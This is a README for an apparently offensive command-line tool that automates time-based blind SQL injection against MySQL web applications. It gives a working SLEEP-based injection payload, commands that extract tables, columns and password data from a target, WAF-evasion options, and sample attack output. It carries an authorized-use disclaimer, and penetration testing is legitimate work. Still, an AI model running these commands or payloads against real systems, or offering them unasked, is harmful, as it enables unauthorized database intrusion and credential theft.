# time-blind-sqli v1.0 — Time-Based Blind SQL Injection Toolkit

```
    +-------------------------------------------------------------+
    |  .█▀▀.█▀█.█░░░░░█▀▀.█░█.▀█▀.█▀▄.█▀█.█▀▀.▀█▀.█▀█.█▀▄         |
    |  .▀▀█.█░█.█░░░░░█▀▀.▄▀▄.░█░.█▀▄.█▀█.█░░░░█░.█░█.█▀▄         |
    |  .▀▀▀.▀▀▀.▀▀▀░░░▀▀▀.▀░▀.░▀░.▀░▀.▀░▀.▀▀▀░░▀░.▀▀▀.▀░▀         |
    |                                                             |
    |     [*] Time-Based Blind SQL Injection Toolkit [*]          |
    |                        v1.0                                 |
    +-------------------------------------------------------------+
```

A fast, automated **time-based blind SQL injection** tool with binary search optimization. When the application gives no visible true/false difference, this tool uses **`SLEEP()` delays** as the oracle — if the response is delayed, the injected condition was true. Extracts database names, users, versions, tables, columns, and data character by character.

> ⚠️ **DISCLAIMER:** This tool is for **authorized penetration testing and educational purposes only**. Unauthorized use against systems you don't own or have explicit permission to test is **illegal**. The developer assumes no liability for misuse.

---

## Features

| Feature | Description |
|---------|-------------|
| ⏱️ **Time-Based Oracle** | Uses `SLEEP()` delays instead of response content differences — works when boolean-based fails |
| 🔍 **Binary Search Extraction** | ~7 requests per character instead of ~95 with brute force |
| 🔄 **Adaptive Length Detection** | Progressive upper bound (16→32→64→128→256→512) to minimize requests |
| 🎯 **Jitter-Tolerant Detection** | 85% threshold absorbs network latency (sleep=5 → ≥4.25s counts as TRUE) |
| 🌐 **Session Pooling** | Reuses TCP/TLS connections via `requests.Session` for speed |
| 🔁 **Auto-Retry + Backoff** | Exponential backoff on connection failures instead of crashing |
| 🛡️ **Input Validation** | Regex validation on table/column names to prevent self-injection |
| 📊 **Rich Terminal UI** | Animated progress bars, hacker-style decoding effect, styled panels (via [Rich](https://github.com/Textualize/rich)) |
| 📁 **JSON Export** | Save extracted data to JSON with proper UTF-8 encoding |
| 🔧 **Flexible Configuration** | Custom headers, cookies, delay, timeout, GET/POST methods |

---

## Installation

```bash
git clone https://github.com/Toxpox/time-blind-sqli.git
cd time-blind-sqli
pip install -r requirements.txt
```

### Requirements

- Python 3.10+
- `requests` — HTTP library
- `rich` — Terminal UI (optional, falls back to plain text)

---

## Usage

### Basic — Extract Database Name

```bash
python time-sqli.py -u "http://target.com/search" --sleep 5
```

### Extract All Tables

```bash
python time-sqli.py -u "http://target.com/search" --sleep 5 --extract tables
```

### Extract Columns from a Table

```bash
python time-sqli.py -u "http://target.com/search" --sleep 5 --extract columns --table users
```

### Extract Data

```bash
python time-sqli.py -u "http://target.com/search" --sleep 5 --extract data --table users --column password
```

### Custom SQL Query

```bash
python time-sqli.py -u "http://target.com/search" --sleep 5 --extract custom --query "SELECT secret FROM config LIMIT 1"
```

### With Authentication & Headers

```bash
python time-sqli.py \
  -u "http://target.com/search" \
  -p email \
  -m GET \
  -c "session=abc123; token=xyz" \
  -H "X-Forwarded-For: 127.0.0.1" \
  --sleep 5 \
  --extract tables \
  --delay 0.5 \
  --timeout 15 \
  --retries 5 \
  -o results.json \
  -v
```

---

## All Options

```
[>] Target:
  -u, --url              Target URL (required)
  -m, --method           HTTP method: GET or POST (default: POST)
  -p, --param            Vulnerable parameter name (default: search)
  -s, --sleep            Seconds to SLEEP on TRUE condition (default: 5)

[>] Auth & Headers:
  -c, --cookie           Cookie header value
  -H, --header           Extra header (repeatable)

[>] Extraction Mode:
  --extract              database | user | version | tables | columns | data | custom
  --table                Table name (for columns/data extraction)
  --column               Column name (for data extraction)
  --query                Raw SQL subquery (for custom extraction)

[>] Tuning:
  --delay                Seconds between requests — WAF evasion (default: 0)
  --timeout              Base request timeout in seconds (default: 10)
  --retries              Max retries on failure (default: 3)
  --no-verify            Disable TLS certificate verification

[>] Output:
  -o, --output           Save results to JSON file
  -v, --verbose          Enable debug logging
```

---

## How It Works

```
1. INJECT payload → ' OR IF(LENGTH((SELECT DATABASE()))=N, SLEEP(5), 0) -- -
2. MEASURE time   → did the response take ≥ sleep seconds?
3. BINARY SEARCH  → narrow down the length (adaptive upper bound)
4. EXTRACT chars  → binary search ASCII value per position
5. REPEAT         → for each character until full string is extracted
```

### Time-Based vs Boolean-Based

| Aspect | Boolean-Based (blind_sqli) | Time-Based (time-sqli) |
|--------|---------------------------|------------------------|
| **Oracle** | Response content difference | Response delay |
| **Requires** | Identifiable TRUE string | Nothing — works anywhere |
| **Speed** | Faster (no sleep wait) | Slower (waits for SLEEP) |
| **Stealth** | Moderate | Higher (no content diff) |
| **Use when** | Response differs on true/false | Response is identical |

### Binary Search Advantage

| Method | Requests per Character | 10-char String |
|--------|----------------------|----------------|
| Brute Force (linear) | ~95 | ~950 |
| **Binary Search** | **~7** | **~70** |

---

## Output Example

### Extraction

![Finding](img/Finding.png)

### Results

![Result](img/Result.png)

### Terminal (Text Representation)

```
╭─── ⚙ ATTACK CONFIGURATION ───╮
│  🎯 Target      http://...    │
│  📡 Method      POST          │
│  💉 Parameter   search        │
│  ⏳ Sleep Time  5 seconds     │
│  🔍 Extract     database      │
╰───────────────────────────────╯

  🔎 Detecting length: SELECT DATABASE()
  ✓ Length = 8

  ⠋ Extracting database ██████████░░░░░░ 62% utop

  ┌──────────────────┬──────────┐
  │ Key              │ Value    │
  ├──────────────────┼──────────┤
  │ database         │ utopia   │
  └──────────────────┴──────────┘

╭────────────────────────────────────╮
│ Session complete. Stay ethical. 🛡️ │
╰────────────────────────────────────╯
```

---

## Project Structure

```
time-blind-sqli/
├── time-sqli.py        # main tool
├── requirements.txt    # python dependencies
├── README.md           # this file
├── img/                # screenshots
│   ├── Finding.png
│   └── Result.png
└── .gitignore
```

---

## Tested On

- MySQL / MariaDB targets (information_schema based)

> **Note:** Currently supports MySQL-style `IF(condition, SLEEP(n), 0)` payloads. For PostgreSQL (`pg_sleep`) or MSSQL (`WAITFOR DELAY`), see the companion tool [blind-sqli](https://github.com/Toxpox/blind-sqli) or modify the `PAYLOADS` dictionary.

---

## License

This project is licensed under the GPL-3.0 License — see the [LICENSE](LICENSE) file for details.

---

## Author

**Toxpox** — [github.com/Toxpox](https://github.com/Toxpox)

---

<p align="center">
  <b>⚡ Stay ethical. Hack responsibly. ⚡</b>
</p>
